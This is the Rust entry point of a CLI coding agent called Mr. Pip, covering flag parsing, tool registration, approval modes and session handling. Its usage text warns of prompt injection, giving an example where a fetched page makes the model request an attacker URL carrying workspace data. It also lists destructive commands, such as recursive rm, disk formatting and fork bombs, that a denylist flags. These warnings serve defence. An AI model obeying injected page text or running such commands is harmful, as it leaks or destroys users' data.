use mr_pip::{
    agent::{Agent, ModelClient},
    api::AnthropicClient,
    bash::register_bash,
    chat::{self, Approvals, Prompt, Stats},
    code_search::register_code_search,
    config::{
        self, Api, Config, ConfigFile, context_window, max_tokens, sessions_enabled,
        web_search_enabled,
    },
    edit_file::register_edit_file,
    line_editor::{RawMode, spawn_input, spawn_keys},
    list_files::register_list_files,
    read_file::register_read_file,
    render::{Style, banner, short_path},
    responses::ResponsesClient,
    session::{self, Session},
    terminal::{ChatOptions, run_chat_with_prompts},
    tools::{Cancellation, ToolContext, ToolRegistry},
    web_fetch::register_web_fetch,
};
use serde_json::json;
use std::{ffi::OsString, io, path::PathBuf, process::ExitCode, sync::Arc};
use tokio::sync::mpsc::Receiver;

const USAGE: &str = "Usage: mrpip [--verbose] [--no-tools | --workspace PATH] [--auto-web-fetch] [--purr | --dangerously-purr] [--resume ID]\n\nSettings are read from MRPIP_* env vars, then ~/.mrpip/config (`key = value` lines, mode 0600):\n  api         MRPIP_API       responses (OpenAI Responses API, default) or anthropic (Messages API)\n  base_url    MRPIP_BASE_URL  API root, e.g. https://api.openai.com/v1\n  api_key     MRPIP_API_KEY   credential sent only to base_url\n  model       MRPIP_MODEL     model ID\n  max_tokens  MRPIP_MAX_TOKENS  output budget (default 4096)\n  sessions    MRPIP_SESSIONS  on (default) saves every session to ~/.mrpip/sessions/<id>.jsonl; off\n  context_window  MRPIP_CONTEXT_WINDOW  the model's context window in tokens, so /usage can show how full it is (optional)\n  web_search  MRPIP_WEB_SEARCH  on lets the model use the provider's hosted web_search tool (needs tools and a provider that runs it;\n              queries go to the provider); off (default)\nTools are on by default: read_file, list_files, code_search, bash, edit_file and web_fetch (responses API; Linux kernel 5.6+).\n  With api = anthropic, chat is text-only. --no-tools turns tools off; --tools insists on them.\n  Every bash command, file edit and web fetch is shown and happens only if you answer y. bash's working directory is the\n  workspace, but that is NOT a sandbox: approved commands can reach any path or the network.\n--workspace PATH: tool workspace (default: startup working directory).\n--auto-web-fetch: fetch every web_fetch URL without asking, for this run only (never saved to config). bash and file edits\n  still ask. Risky: a fetched URL can carry workspace data out (a page can tell the model to request\n  https://attacker/?q=<your data>) and can reach localhost and private-network hosts.\n--purr: approve file edits, web fetches and bash commands without asking, for this run only (never saved to config or a\n  session), unless a guard flags the bash command: recursive rm, disk formatting and raw-device writes, git reset --hard,\n  git clean -f, force pushes, recursive chmod/chown of system or home directories, shutdown/reboot, fork bombs, and\n  anything it cannot analyse. Flagged commands ask as usual, with the reason. Each action is still shown.\n  The guard is a short denylist, NOT a sandbox and NOT a promise of safety: it cannot see what a script, build tool or\n  interpreter does, edits and network access are not checked, and anything the model reads can steer it.\n--dangerously-purr: approve EVERY bash command, file edit and web fetch without asking, for this run only. NOTHING IS\n  CHECKED. bash is not sandboxed: the model can run any command, reach outside the workspace, change or delete anything\n  you can, and reach the network, with nobody checking. Use only where a mistake is cheap to undo.\n--resume ID: continue a saved session (ID is its file name without .jsonl, or `last`).\n  Session logs hold everything the model saw, including file contents and command output; never the API key.\n--version: print the version and exit.\n--verbose: also log API request/response metadata and raw tool inputs and outputs to stderr\n  (bash commands, file contents and search results are printed unredacted; the API key never is).\n  Without it, each tool line shows the call's inputs with likely credentials replaced by [redacted]: best effort,\n  not a security boundary.\nWorkspace symlinks and '..' segments are rejected.\nIn chat, /help lists slash commands (/new, /resume, /sessions, /model, /config, /usage, /tools, /compact, /exit).";

#[derive(Default)]
struct Options {
    /// `--tools` (Some(true)) or `--no-tools` (Some(false)); default on.
    tools: Option<bool>,
    verbose: bool,
    auto_web_fetch: bool,
    /// `--purr` ("guarded", #69) or `--dangerously-purr` ("dangerous", #68).
    purr: Option<&'static str>,
    workspace: Option<PathBuf>,
    resume: Option<String>,
}

fn options(args: Vec<OsString>) -> Result<Options, &'static str> {
    let mut options = Options::default();
    let mut args = args.into_iter();
    while let Some(arg) = args.next() {
        if arg == "--tools" && options.tools.is_none() {
            options.tools = Some(true);
        } else if arg == "--no-tools" && options.tools.is_none() {
            options.tools = Some(false);
        } else if arg == "--verbose" && !options.verbose {
            options.verbose = true;
        } else if arg == "--auto-web-fetch" && !options.auto_web_fetch {
            options.auto_web_fetch = true;
        } else if arg == "--purr" || arg == "--dangerously-purr" {
            if options.purr.is_some() {
                return Err("give --purr or --dangerously-purr once, not both");
            }
            options.purr = Some(if arg == "--purr" {
                "guarded"
            } else {
                "dangerous"
            });
        } else if arg == "--workspace" && options.workspace.is_none() {
            let path = args
                .next()
                .filter(|path| !path.is_empty() && !path.to_string_lossy().starts_with("--"))
                .ok_or("--workspace requires a nonempty directory path")?;
            options.workspace = Some(path.into());
        } else if arg == "--resume" && options.resume.is_none() {
            let id = args
                .next()
                .and_then(|id| id.into_string().ok())
                .filter(|id| !id.is_empty() && !id.starts_with("--"))
                .ok_or("--resume requires a session id or `last`")?;
            options.resume = Some(id);
        } else {
            return Err(
                "usage: mrpip [--verbose] [--no-tools | --workspace PATH] [--auto-web-fetch] [--purr | --dangerously-purr] [--resume ID] (see --help)",
            );
        }
    }
    if options.workspace.is_some() && options.tools == Some(false) {
        return Err("--workspace needs tools; drop --no-tools");
    }
    if options.auto_web_fetch && options.tools == Some(false) {
        return Err("--auto-web-fetch needs tools; drop --no-tools");
    }
    if options.purr.is_some() && options.tools == Some(false) {
        return Err("--purr and --dangerously-purr need tools; drop --no-tools");
    }
    Ok(options)
}

#[tokio::main]
async fn main() -> ExitCode {
    match run().await {
        Ok(()) => ExitCode::SUCCESS,
        Err(error) => {
            eprintln!("error: {error}");
            ExitCode::FAILURE
        }
    }
}

async fn run() -> Result<(), Box<dyn std::error::Error>> {
    let args: Vec<_> = std::env::args_os().skip(1).collect();
    if matches!(args.as_slice(), [flag] if flag == "--help" || flag == "-h") {
        println!("{USAGE}");
        return Ok(());
    }
    if matches!(args.as_slice(), [flag] if flag == "--version" || flag == "-V") {
        println!("mrpip {}", env!("CARGO_PKG_VERSION"));
        return Ok(());
    }
    let options = options(args)?;
    let file = ConfigFile::load()?;
    let max_tokens = max_tokens(&file)?;
    let save = sessions_enabled(&file)?;
    let context_window = context_window(&file)?;
    let web_search = web_search_enabled(&file)?;
    if options.resume.is_some() && !save {
        return Err("--resume needs sessions = on".into());
    }
    // Validate and pin authority before discovery or any inference request.
    let (confirmation, mut prompts) = Approvals::new();
    // Tools are on by default (responses only); `--tools` with anthropic fails below.
    let api = config::api(&file)?;
    let tools = if options.tools.unwrap_or(api == Api::Responses) {
        let workspace = match options.workspace {
            Some(workspace) => workspace,
            None => std::env::current_dir().map_err(|_| "cannot resolve startup workspace")?,
        };
        let mut registry = ToolRegistry::default();
        register_read_file(&mut registry, &workspace)?;
        register_list_files(&mut registry, &workspace)?;
        register_code_search(&mut registry, &workspace)?;
        register_bash(&mut registry, &workspace)?;
        register_edit_file(&mut registry, &workspace)?;
        register_web_fetch(
            &mut registry,
            options.auto_web_fetch || options.purr.is_some(),
        )?;
        Some((
            registry,
            ToolContext {
                workspace,
                confirmation: Some(Arc::new(confirmation)),
                cancellation: Cancellation::default(),
            },
        ))
    } else {
        None
    };
    let config = Config::load(&file)?;
    let api_name = match config.api {
        Api::Anthropic => "anthropic",
        Api::Responses => "responses",
    };
    // Settings only: the key and auth headers are never written.
    let settings = json!({
        "version": env!("CARGO_PKG_VERSION"),
        "api": api_name,
        "base_url": config.base_url,
        "model": config.model,
        "max_tokens": max_tokens,
        "context_window": context_window,
        "tools": tools.is_some(),
        // Hosted search rides on tool rounds, so it follows --no-tools (#54).
        "web_search": web_search && tools.is_some(),
        "workspace": tools.as_ref().map(|(_, context)| &context.workspace),
        "auto_web_fetch": options.auto_web_fetch && tools.is_some(),
        // "guarded", "dangerous" or null. This run's flag only: never read back on resume.
        "purr": options.purr.filter(|_| tools.is_some()),
    });
    let (mut history, mut stats) = (Vec::new(), Stats::default());
    let session = match (&options.resume, save) {
        (Some(id), _) => {
            let resumed = chat::resume(id, &settings)?;
            history = resumed.history;
            stats = Stats::resumed(&resumed.usage);
            Some(resumed.session)
        }
        (None, true) => Some(Session::create(settings.clone())?),
        (None, false) => None,
    };
    let style = Style::detect(options.verbose);
    if style.tty {
        let workspace = tools
            .as_ref()
            .map(|(_, context)| short_path(&context.workspace));
        let mut info = vec![
            format!("Mr. Pip v{}", env!("CARGO_PKG_VERSION")),
            format!("model      {} ({api_name})", config.model),
            match workspace {
                Some(workspace) => format!("workspace  {workspace}"),
                None => "tools      off".into(),
            },
            match (&session, &options.resume) {
                (Some(session), Some(_)) => {
                    format!("resumed    {} ({} items)", session.id, history.len())
                }
                (Some(session), None) => format!("session    {}", session.id),
                (None, _) => "session    not saved".into(),
            },
        ];
        if settings["purr"] == "dangerous" {
            info.push("approvals  OFF: ANY bash command runs unasked (--dangerously-purr)".into());
        } else if settings["purr"] == "guarded" {
            info.push("approvals  auto; bash behind a denylist, NOT a sandbox (--purr)".into());
        } else if settings["auto_web_fetch"] == true {
            info.push("web_fetch  auto-approved (--auto-web-fetch)".into());
        }
        eprintln!("{}", banner(style.color, &info));
    }
    match (config.api, tools) {
        (Api::Anthropic, Some(_)) => {
            Err("--tools requires api = responses; the anthropic API is text-only".into())
        }
        (Api::Anthropic, None) => {
            let client = AnthropicClient::new(&config.api_key, &config.base_url)?;
            let mut agent = Agent::new(client, config.model, max_tokens);
            agent.set_instructions(chat::system_prompt(None, &session::today()));
            agent.set_history(history);
            run_chat(agent, &mut prompts, style, session, settings, stats).await
        }
        (Api::Responses, tools) => {
            let client = ResponsesClient::new(&config.api_key, &config.base_url)?
                .with_web_search(settings["web_search"] == true);
            let workspace = tools.as_ref().map(|(_, context)| context.workspace.clone());
            let mut agent = match tools {
                Some((registry, context)) => {
                    Agent::with_tools(client, config.model, max_tokens, registry, context)?
                }
                None => Agent::new(client, config.model, max_tokens),
            };
            let mut prompt = chat::system_prompt(workspace.as_deref(), &session::today());
            if let Some(workspace) = &workspace {
                prompt += &chat::git_snapshot(workspace).await;
                let home = std::env::var_os("HOME").filter(|home| !home.is_empty());
                prompt += &chat::project_instructions(
                    workspace,
                    home.as_deref().map(std::path::Path::new),
                );
            }
            agent.set_instructions(prompt);
            agent.set_history(history);
            run_chat(agent, &mut prompts, style, session, settings, stats).await
        }
    }
}

async fn run_chat<C: ModelClient>(
    mut agent: Agent<C>,
    prompts: &mut Receiver<Prompt>,
    style: Style,
    session: Option<Session>,
    settings: serde_json::Value,
    stats: Stats,
) -> Result<(), Box<dyn std::error::Error>> {
    // Register the signal handler before starting input or sending a request.
    // A detached input thread can block on stdin without blocking runtime exit.
    let mut interrupt = tokio::signal::unix::signal(tokio::signal::unix::SignalKind::interrupt())?;
    let shutdown = async move {
        interrupt.recv().await;
    };
    // On a terminal, keystrokes are read raw and edited by the chat loop; the
    // guard restores the terminal on every return path, including errors.
    let (_raw, mut input) = if style.tty {
        (Some(RawMode::enable()?), spawn_keys()?)
    } else {
        (None, spawn_input(io::BufReader::new(io::stdin()))?)
    };
    let mut options = ChatOptions {
        style,
        session,
        settings,
        stats,
    };
    run_chat_with_prompts(
        &mut agent,
        &mut input,
        prompts,
        &mut io::stdout(),
        &mut io::stderr(),
        shutdown,
        &mut options,
    )
    .await?;
    // Commands may have switched sessions (#44); name the current one.
    if let Some(session) = options.session {
        eprintln!("session saved: mrpip --resume {}", session.id);
    }
    Ok(())
}
